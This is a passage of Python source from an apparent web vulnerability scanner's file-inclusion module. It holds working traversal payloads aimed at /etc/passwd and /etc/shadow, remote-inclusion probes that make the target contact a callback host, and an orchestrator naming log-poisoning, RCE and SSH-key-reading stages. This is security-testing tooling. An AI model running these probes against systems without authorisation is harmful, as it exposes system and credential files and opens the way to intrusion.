                    body = getattr(resp, "text", "")[:3000]
                    hit = _lfi_sensitive_content(body)
                    if hit:
                        finding = {
                            "vuln_type": "LFI — Null Byte Bypass (PHP < 5.3.4)",
                            "url": test_url,
                            "severity": "Critical",
                            "description": (
                                f"LFI null byte bypass (%00) succeeded for {tfile!r}. "
                                "Target is likely running PHP < 5.3.4 with register_globals or "
                                "unsafe file-inclusion logic."
                            ),
                            "evidence": {
                                "file": tfile,
                                "payload": null_payload,
                                "hit": hit,
                                "snippet": body[:200],
                                "status": resp.status_code,
                            },
                        }
                        results.append(finding)
                        self.report_finding(**finding)
                        return results
                except Exception as exc:
                    logger.debug("[PHPWrapperProber] nullbyte %s: %s", null_payload, exc)

        # --- Double-encode filter bypass probe ---
        for denc in _DOUBLE_ENCODED_TRAVERSAL[:2]:
            for tfile in ("/etc/passwd", "etc/passwd"):
                double_payload = denc + tfile.lstrip("/")
                for test_url in _inject_lfi(target, double_payload)[:1]:
                    try:
                        resp = self.session.get(test_url, timeout=8)
                        body = getattr(resp, "text", "")[:3000]
                        hit = _lfi_sensitive_content(body)
                        if hit:
                            finding = {
                                "vuln_type": "LFI — Double-Encoded Traversal Filter Bypass",
                                "url": test_url,
                                "severity": "High",
                                "description": (
                                    f"Double-encoded path traversal ({denc!r}) bypassed input filters. "
                                    f"File: {tfile!r}. Content: {hit!r}"
                                ),
                                "evidence": {
                                    "payload": double_payload,
                                    "file": tfile,
                                    "hit": hit,
                                    "snippet": body[:200],
                                    "status": resp.status_code,
                                },
                            }
                            results.append(finding)
                            self.report_finding(**finding)
                            return results
                    except Exception as exc:
                        logger.debug("[PHPWrapperProber] doubleenc %s: %s", double_payload, exc)

        return results


# ===========================================================================
# LFIScanner — Orchestrator
# ===========================================================================
class LFIRFIOOBProber(_LFIProberBase):
    """Kör LFI/RFI: dosya-okuyan parametreye bir uzak-URL (RFI) ya da UNC yolu enjekte
    eder; sunucu getirmeye çalışırsa OOB (DNS/HTTP/SMB) geri çağrısı tetiklenir. Yansıma
    gerekmez — ``allow_url_include`` açık RFI ve SSRF-üzeri-LFI gibi kör durumları yakalar.
    Callback'ler finalize'da ``run_oast_verification`` ile "oast" kovasına yazılır. OAST
    domain YOKKEN sessizce atlanır: görülemeyen kanala körlemesine istek onaylanamaz ve
    hedefi 3. tarafa sızdırır (cmdi/ssti OOB ile aynı ilke)."""
    name = "lfi_rfi_oob"

    def run(self, target: str, **kwargs) -> List[Dict]:
        domain = self._get_oast_domain()
        if not domain:
            logger.debug("[LFI OOB] OAST domain yapılandırılmadı — kör RFI/OOB atlandı")
            return []
        parsed = urlparse(target)
        params = parse_qsl(parsed.query, keep_blank_values=True)
        # Dosya-okuyan aday parametre(ler); yoksa tüm query parametreleri.
        candidates = [p for p, v in params if _is_lfi_candidate(p, v)] or [p for p, _ in params]
        sent = 0
        for pname in candidates:
            host = self._oob_host(domain)
            rfi_values = [
                f"http://{host}/x",
                f"https://{host}/x",
                f"//{host}/x",                  # protokol-göreli
                f"http://{host}/x?",
                f"\\\\{host}\\x",               # UNC (Windows SMB → DNS/SMB callback)
            ]
            for val in rfi_values:
                test_url = _with_param(target, pname, val)
                try:
                    self.session.get(test_url, timeout=8, allow_redirects=False)
                    sent += 1
                except Exception as exc:
                    logger.debug("[LFI OOB] %s: %s", pname, exc)
        logger.info("[LFI OOB] %d kör RFI/OOB yük gönderildi (domain=%s) — "
                    "callback'ler finalize'da raporlanır", sent, domain)
        return []


class LFIScanner(_LFIProberBase):
    """
    LFI orchestrator:
    Traversal -> LogPoison -> ProcEnviron -> PHPFilterChain -> SSHKey
    -> LogPoisoningProber -> PHPWrapperProber -> RFI/OOB
    """
    name = "lfi"

    def run(self, target: str, **kwargs) -> List[Dict]:
        all_results: List[Dict] = []
        probers = [
            LFIDirectoryTraversalProber(session=self.session, results=self.results),
            LFILogPoisoningChain(session=self.session, results=self.results),
            LFIProcEnvironRCE(session=self.session, results=self.results),
            LFIPHPFilterChain(session=self.session, results=self.results),
            LFISSHKeyReader(session=self.session, results=self.results),
            LogPoisoningProber(session=self.session, results=self.results),
            PHPWrapperProber(session=self.session, results=self.results),
            LFIRFIOOBProber(session=self.session, results=self.results),
        ]
        for prober in probers:
            try:
                res = prober.run(target, **kwargs)
                all_results.extend(res)
            except Exception as exc:
                logger.warning("[LFIScanner] %s failed: %s", prober.name, exc)

        # nginx alias traversal + client-side path traversal — host düzeyi:
        # çağıran aynı host'ta birden çok hedef tararken yalnız bir kez koşar.
        if not kwargs.get("skip_host_probes"):
            try:
                nginx_results = self._test_nginx_alias_traversal(target)
                all_results.extend(nginx_results)
            except Exception as exc:
                logger.debug("[LFIScanner] nginx alias probe failed: %s", exc)

        return all_results

    def _test_nginx_alias_traversal(self, url: str) -> List[Dict]:
        """
        nginx off-by-slash alias traversal — /static../etc/passwd
        ve client-side path traversal (webpack/static asset bypass).
        """
        import re
        from urllib.parse import urlparse, urljoin

        results: List[Dict] = []
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"

        # nginx alias: /static/ aliased to /var/www/static/ → /static../secret leaks /var/www/secret
        alias_traversal_paths = [
            "/static../etc/passwd",
            "/static../etc/shadow",
            "/assets../etc/passwd",
            "/files../etc/passwd",
            "/media../etc/passwd",
            "/uploads../etc/passwd",
            "/css../etc/passwd",
            "/js../etc/passwd",
            "/img../etc/passwd",
            "/images../etc/passwd",
            # webpack-bundled app bypass
            "/static/..%2f..%2f..%2fetc%2fpasswd",
            "/assets/..%2f..%2fetc%2fpasswd",
        ]

        sensitive_re = re.compile(r"root:x:0:|daemon:|/bin/bash|/bin/sh", re.IGNORECASE)

        for path in alias_traversal_paths:
            test_url = urljoin(base, path)
            try:
                resp = self.session.get(test_url, timeout=8, allow_redirects=False)
                body = resp.text or ""
                if resp.status_code == 200 and sensitive_re.search(body):
                    finding = {
                        "vuln_type": "nginx Alias Traversal (Off-by-Slash)",
                        "url": test_url,
                        "severity": "Critical",
                        "evidence": f"Sensitive file content via alias path: {path!r}",
                        "description": (
                            "nginx alias misconfiguration — off-by-slash in location block "
                            "allows directory traversal outside the intended alias root."
                        ),
                    }
                    results.append(finding)
                    self.report_finding(**finding)
                    return results
            except Exception as exc:
                logger.debug("[nginx alias] %s: %s", path, exc)

        return results


def run(url: str, session=None, results: dict = None, debug: bool = False, **kwargs) -> List[Dict]:
    """Module-level adapter."""
    scanner = LFIScanner(session=session, results=results or {}, debug=debug)
    return scanner.run(url, **kwargs)
